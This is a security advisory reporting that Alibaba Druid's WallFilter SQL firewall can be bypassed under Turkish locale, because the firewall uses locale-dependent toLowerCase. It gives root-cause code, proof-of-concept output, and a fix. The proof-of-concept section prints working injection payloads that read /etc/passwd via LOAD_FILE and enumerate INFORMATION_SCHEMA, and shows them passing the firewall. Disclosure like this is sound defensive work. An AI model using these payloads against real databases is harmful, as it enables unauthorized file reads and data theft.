# Alibaba Druid WallFilter locale-dependent case normalization allows deny-list bypass under Turkish locale

**Date:** 2026-12-14
**Target:** Alibaba Druid 1.2.20 – 1.2.28 (and earlier 1.x), `com.alibaba.druid.wall`
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)
**Status:** Unfixed in 1.2.28 (current release), verified 2026-12-14.

---

## 1. Metadata

| Field | Value |
|---|---|
| Product | Alibaba Druid (JDBC connection pool + SQL parser / SQL firewall) |
| Upstream | alibaba/druid — https://github.com/alibaba/druid |
| Coordinates | `com.alibaba:druid` |
| Verified affected versions | 1.2.20, 1.2.24, 1.2.26, 1.2.28 (1.2.28 is current release and latest tag) |
| Component | `com.alibaba.druid.wall` — `WallProvider` / `WallVisitorUtils` / `MySqlWallVisitor` |
| Vulnerability class | Improper Handling of Case Sensitivity; Improper Input Validation |
| CWE | **CWE-178** (Improper Handling of Case Sensitivity); CWE-184 (Incomplete Blacklist); CWE-20 |
| Attack vector | Network (indirect): attacker-supplied SQL reaching a WallFilter-protected datasource |
| Impact | SQL-injection protection bypass (deny function / deny schema rules失效) |
| Suggested CVSS 3.1 | `CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:N/A:N` → **5.6 (Medium)** |
| Distinct from | Already-reported DoS in this product (`CNNVD-2026-33604140`, CWE-674 recursion); different component, root cause and impact |

## 2. Summary

Druid's SQL firewall (WallFilter) enforces its deny-function / deny-schema blacklists by
lower-casing both the configured blacklist entries and the runtime identifier with the
**default-locale** `String.toLowerCase()`. Under the Turkish locale (`tr-TR`, and other
locales in the same family such as `az-AZ`), the uppercase letter `I` (`U+0049`) folds to
the dotless `ı` (`U+0131`) instead of the ASCII `i` (`U+0069`). As a result, an attacker who
writes a blacklisted identifier in uppercase no longer matches the blacklist:

- `LOAD_FILE`.toLowerCase() → `load_fıle` (dotless i), which is **not** equal to the
  blacklist entry `load_file`;
- `INFORMATION_SCHEMA`.toLowerCase() → `ınformatıon_schema`, which is **not** equal to
  the blacklist entry `information_schema`.

The SQL firewall therefore accepts the uppercase form while the MySQL server treats
`LOAD_FILE` and `load_file`, `INFORMATION_SCHEMA` and `information_schema` as identical —
so a protected injection payload is executed. The lowercase form remains blocked in both
locales, which isolates the root cause to the locale-dependent `I → ı` fold rather than
to any general blacklist weakness.

This is a defense-in-depth bypass: it is reachable when an application (a) has a
concatenation-based SQL injection point, and (b) relies on Druid WallFilter as the SQLi
control, running under an affected JVM default locale. The condition on the locale is
captured by `AC:H`.

## 3. Root cause

### 3.1 Blacklist entries are normalized with default-locale `toLowerCase()`

When a `WallConfig` is constructed with the config directory, the deny lists are loaded
from `META-INF/druid/wall/mysql/deny-*.txt` and each line is folded with the
**locale-sensitive** overload:

```java
// WallVisitorUtils.readFromInputStream(Set<String> names, InputStream in)
line = line.trim();
if (line.length() > 0) {
    line = line.toLowerCase();          // default locale  <-- defect
    names.add(line);
}
```

`deny-function.txt` contains (among others) `load_file`, `benchmark`, `sleep`, `user`;
`deny-schema.txt` contains `information_schema`, `mysql`, `performance_schema`.

### 3.2 Runtime identifiers are folded the same locale-sensitive way

```java
// WallVisitorUtils.checkFunction()
String methodName = x.getMethodName().toLowerCase();   // default locale
...
if (provider.checkDenyFunction(methodName)) {
    return;                                            // not in deny set -> allowed
}
...
if (isWhereOrHaving(x) || checkSqlExpr(x)) {
    addViolation(visitor, ErrorCode.FUNCTION_DENY, "deny function : " + methodName, x);
}

// WallProvider.checkDenyFunction()
public boolean checkDenyFunction(String functionName) {
    if (functionName == null) return true;
    functionName = functionName.toLowerCase();         // default locale
    return !getConfig().getDenyFunctions().contains(functionName);
}

// WallProvider.checkDenySchema() — same pattern
schemaName = schemaName.toLowerCase();
return !getConfig().getDenySchemas().contains(schemaName);
```

`checkDenyFunction` / `checkDenySchema` return `true` when the identifier is **not** in
the deny set, i.e. when it should be allowed. Because the runtime `I` folds to `ı`, the
uppercase form misses the blacklist and the correct `addViolation` call is skipped.

### 3.3 The codebase already demonstrates the correct fix

The same source tree uses the locale-safe overload elsewhere:

```java
// SQLParserUtils.java
return normalizedDialectKey.toLowerCase(Locale.ROOT);
return DIALECT_PARSER_PROVIDERS.get(dbType.name().toLowerCase(Locale.ROOT));
// SQLASTOutputVisitor.java
x.getAggType().getText().toLowerCase(Locale.ROOT)
```

This confirms the defect is an omission in the wall module, not an intended design.

## 4. Proof of concept

Environment: OpenJDK 17.0.21.1 (Ubuntu 24.04), Druid jars downloaded from the official
Maven repository. Reproducer: `pocs/LocaleBypassVerify.java`.

### 4.1 API-level evidence (identical code, two JVM locales)

```
===== Locale: ROOT =====
checkDenyFunction(load_file)=false (LOAD_FILE)=false
checkDenySchema(information_schema)=false (INFORMATION_SCHEMA)=false
'LOAD_FILE'.toLowerCase()=load_file | 'INFORMATION_SCHEMA'.toLowerCase()=information_schema

===== Locale: tr-TR =====
checkDenyFunction(load_file)=false (LOAD_FILE)=true       <-- bypass
checkDenySchema(information_schema)=false (INFORMATION_SCHEMA)=true   <-- bypass
'LOAD_FILE'.toLowerCase()=load_fıle | 'INFORMATION_SCHEMA'.toLowerCase()=ınformatıon_schema
```

`false` = identifier is in the deny set (blocked); `true` = not in the deny set (allowed).

### 4.2 End-to-end firewall check (WallProvider.check)

```
===== Locale: ROOT (control) =====
[ROOT] SELECT id FROM t WHERE id=1 UNION SELECT table_name FROM INFORMATION_SCHEMA.TABLES   V=1 BLOCKED  deny schema : information_schema
[ROOT] SELECT id FROM t WHERE id=1 UNION SELECT table_name FROM information_schema.tables   V=1 BLOCKED  deny schema : information_schema
[ROOT] SELECT id FROM t WHERE name=LOAD_FILE('/etc/passwd')                                 V=1 BLOCKED  deny function : load_file
[ROOT] SELECT id FROM t WHERE name=load_file('/etc/passwd')                                 V=1 BLOCKED  deny function : load_file

===== Locale: tr-TR (attack) =====
[tr-TR] SELECT id FROM t WHERE id=1 UNION SELECT table_name FROM INFORMATION_SCHEMA.TABLES   V=0 ALLOWED  <-- bypass
[tr-TR] SELECT id FROM t WHERE id=1 UNION SELECT table_name FROM information_schema.tables   V=1 BLOCKED  deny schema : information_schema
[tr-TR] SELECT id FROM t WHERE name=LOAD_FILE('/etc/passwd')                                 V=0 ALLOWED  <-- bypass
[tr-TR] SELECT id FROM t WHERE name=load_file('/etc/passwd')                                 V=1 BLOCKED  deny function : load_file
```

The lowercase controls remain blocked under tr-TR, confirming the bypass is specific to
the uppercase `I → ı` fold. `BENCHMARK` (no character `I`) is blocked in both locales,
providing a second control.

### 4.3 Version matrix

Probe repeated with four official jars (`pocs/LocaleMatrix.java`):

| Version | ROOT: LOAD_FILE / INFORMATION_SCHEMA | tr-TR: LOAD_FILE / INFORMATION_SCHEMA |
|---|---|---|
| 1.2.20 | BLOCK / BLOCK | ALLOW / ALLOW |
| 1.2.24 | BLOCK / BLOCK | ALLOW / ALLOW |
| 1.2.26 | BLOCK / BLOCK | ALLOW / ALLOW |
| 1.2.28 | BLOCK / BLOCK | ALLOW / ALLOW |

SHA-256 of the jars is recorded in `evidence/jar-sha256.txt`.

## 5. Impact

- **SQL injection protection bypass.** An injection payload using uppercase
  `LOAD_FILE` or `INFORMATION_SCHEMA` passes WallFilter while remaining valid SQL for
  MySQL, enabling arbitrary file read (with FILE privilege) or database metadata
  enumeration through an upstream injection point.
- **Security control silently fails.** The firewall reports no `WallViolation`, so
  violation logging/alerting produces no trace.
- **Scope limitation.** The condition on the JVM default locale (`tr-TR` family) and
  the need for an upstream injection point that relies on WallFilter are reflected in
  `AC:H` / `PR:L`. No direct confidentiality impact is claimed without a reachable
  injection point; with one, `C:H` applies.

## 6. Prerequisites

1. Application uses Alibaba Druid with `WallFilter` enabled (`filters=wall` or proxy
   filter) and a MySQL dbType with the default deny lists.
2. JVM default locale belongs to the `I→ı` family (`tr-TR`, `az-AZ`). This is a
   deployment property of the host/JVM, typically found in Turkish-language systems.
3. The application has a concatenation-based SQL injection surface that the operator
   relies on WallFilter to mitigate.
4. Druid <= 1.2.28 (all tested versions affected).

## 7. Fix

1. Replace every security-relevant `String.toLowerCase()` in the `wall` package with
   `toLowerCase(Locale.ROOT)`, including `WallProvider.checkDenyFunction`,
   `checkDenySchema`, `WallVisitorUtils.readFromInputStream`, `checkFunction`,
   `checkFunctionInTableSource`, `MySqlWallVisitor` variant handling, and the
   `WallConfig` table-normalization helpers.
2. Add a regression test that sets `Locale.setDefault(new Locale("tr","TR"))` and asserts
   that `check("SELECT ... FROM INFORMATION_SCHEMA.TABLES")` and
   `check("... LOAD_FILE(...) ...")` still produce violations.
3. As defense in depth, do not rely on WallFilter as the sole SQLi control; use
   parameterized queries.

## 8. Dedup / novelty

- Different root cause and component from the already-reported Druid DoS
  (`CNNVD-2026-33604140`, CWE-674 uncontrolled recursion in `com.alibaba.druid.sql.parser`):
  this issue is CWE-178 in `com.alibaba.druid.wall`, impact is protection bypass, not DoS.
- Known public WallFilter bypasses were reviewed and are all distinct: comment-based
  `/*! */` bypass (CSNC-2019-022, fixed in 1.1.20), backtick function-name bypass
  (zast-ai/vulnerability-reports), `INTO OUTFILE` bypass (same repository), `current_user`
  without parentheses, and StatView stored XSS. None involves locale-dependent case
  folding; no public CVE/CNVD covers this root cause.
- No corresponding CVE assigned at time of writing.
